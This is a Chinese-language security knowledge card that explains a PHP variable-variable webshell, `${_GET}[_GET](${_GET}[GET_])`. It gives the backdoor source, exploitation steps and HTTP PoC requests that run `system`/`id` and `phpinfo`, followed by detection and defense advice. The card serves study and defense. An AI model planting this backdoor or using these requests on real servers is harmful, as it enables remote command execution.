---
id: web-php-rce-var-var-get-backdoor-dynamic-function-call
title: PHP 变量函数后门 `<?php @${_GET}[_GET](${_GET}[GET_]); ?>`：${_GET} 求值为 $_GET，?_GET=函数名&GET_=实参 调用任意函数
type: scenario
domain: web
path: web/php/rce
technique: php-var-var-get-backdoor-dynamic-function-call
tags:
- php
- webshell
- backdoor
- variable-variable
- dynamic-function-call
- rce
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1506
  verified_at: '2026-12-22T05:07:42+08:00'
  notes: 已对照原文核对：后门内容 <?php @${_GET}[_GET](${_GET}[GET_]); ?> 的变量变量动态函数调用语义（PHP 5/7）与原文 var_dump 结果一致；原文外链截图未落盘，卡内未依赖图片独有细节；卡内无比赛/题目名；dedup 仅 related（其它 PHP 后门写法），非同链；未本地复现。
url: /docs/web/php/rce/web-php-rce-var-var-get-backdoor-dynamic-function-call/
draft: false
kb_aliases:
- 变量函数后门
- ${_GET}[_GET] 后门
- backdoor.php 后门
- PHP 变量变量 webshell
- _GET GET_ 参数后门
- 动态函数调用后门
---

## 一句话结论

Web 目录遗留的 `.backdoor.php` 若内容是 `<?php @${_GET}[_GET](${_GET}[GET_]); ?>`，在 PHP 5/7（未定义常量退化为字符串）下等价于 `@$_GET['_GET']($_GET['GET_'])`：`_GET` 参数当函数名、`GET_` 参数当实参，例如 `?_GET=system&GET_=whoami`（或 `?_GET=assert&GET_=...`）即可调用任意 PHP 函数，是可直接利用的一句话后门。

## 原理

- PHP 可变变量语法 `${expr}`：先对 `expr` 求值得到字符串，再把它当变量名取变量。`${_GET}` 里的 `_GET` 是未定义常量，PHP 5/7（@ 抑制下）把它当字符串 `'_GET'`，于是 `${_GET}` 等价于 `${'_GET'}`，即名字为 `_GET` 的变量 `$_GET`。
- 数组下标同理：`[ _GET ]`、`[ GET_ ]` 里的裸词也是未定义常量，取字符串 `'_GET'`、`'GET_'`；所以 `${_GET}[_GET]` = `$_GET['_GET']`，`${_GET}[GET_]` = `$_GET['GET_']`。
- 整个语句因此等价于 `@$_GET['_GET']($_GET['GET_']);` —— 动态函数调用（可变函数）：`$_GET['_GET']` 的值作函数名，`$_GET['GET_']` 的值作唯一实参，`@` 抑制报错。
- 与常见的 `eval($_POST[x])` 一句话不同：代码里没有 `eval`/`assert` 字面量，靠“参数当函数名”调用（如 `system`、`passthru`、`assert`、`phpinfo`、`file_get_contents` 等），通常用作隐蔽后门；PHP 8 下未定义常量直接抛 Error，该写法不再成立。

## 触发条件

- Web 可访问目录存在内容为 `<?php @${_GET}[_GET](${_GET}[GET_]); ?>` 的 PHP 文件（原文为 `.backdoor.php`）。
- PHP 版本为 5.x 或 7.x（未定义常量转字符串的宽容行为；PHP 7.2+ 起报 Deprecated，PHP 8 报 Error）。
- 目标 `disable_functions` 未禁用想调用的函数（如 system/assert）。
- 攻击者能访问该文件（路径已知或可枚举/目录列表）。

## 利用步骤

1. 读源码或扫描发现 `.backdoor.php` 一类文件，确认内容含 `${_GET}` 与 `${_GET}[...]`。
2. 解析参数名：函数名参数为 `_GET`，实参参数为 `GET_`。
3. 构造请求：`/backdoor.php?_GET=system&GET_=whoami`（或 `_GET=assert&GET_=...`、`_GET=passthru&GET_=id`）。
4. 用 `_GET=phpinfo&GET_=1` 等做探测确认；再把 `_GET` 换成 `system`/`passthru` 等执行命令（原文用 `var_dump` 核对出该参数形式）。

## PoC

```php
// 后门原文
<?php @${_GET}[_GET](${_GET}[GET_]); ?>

// 等价语义（PHP 5/7：未定义常量退化为字符串）
@$_GET['_GET']($_GET['GET_']);
```

```http
GET /backdoor.php?_GET=system&GET_=id HTTP/1.1
Host: <target>
```

```http
# 探测
GET /backdoor.php?_GET=phpinfo&GET_=1 HTTP/1.1
Host: <target>
```

## 变体与关联

- 关联 [[web-php-rce-no-alnum-variable-variable-xor-short-webshell]]：同样用 `${}` 可变变量 + 动态函数调用，但那是 18 字节无字母数字异或构造 `_GET` 的 WAF 绕过形态；本卡是现成的变量函数后门代码。
- 关联 [[web-php-rce-ajax-class-function-args-dynamic-dispatch-any-function]]：函数名/参数可控进入动态调用的其它入口。
- 变体：`<?php @$_GET['a']($_GET['b']); ?>`、`$_REQUEST`、`call_user_func` 形式；参数名可任意改。
- 边界：PHP 8 下未定义常量抛 Error；`@` 不能抑制 fatal error。

## 检测与防御

- 检测：扫描 Web 目录 PHP 文件中的变量变量模式 `${_GET}`/`${_POST}`/`${_REQUEST}` + 裸词下标 + `()` 调用；关注 `.backdoor.php`、`.key` 等非正常文件。
- 防御：删除后门文件；`disable_functions` 禁用 system/exec/passthru/assert 等；open_basedir 限制可读目录；升级到 PHP 8（未定义常量报错使该写法失效）。
- 应急：在访问日志中排查对 `.backdoor.php` 的请求及 `_GET=`/`GET_=` 参数。
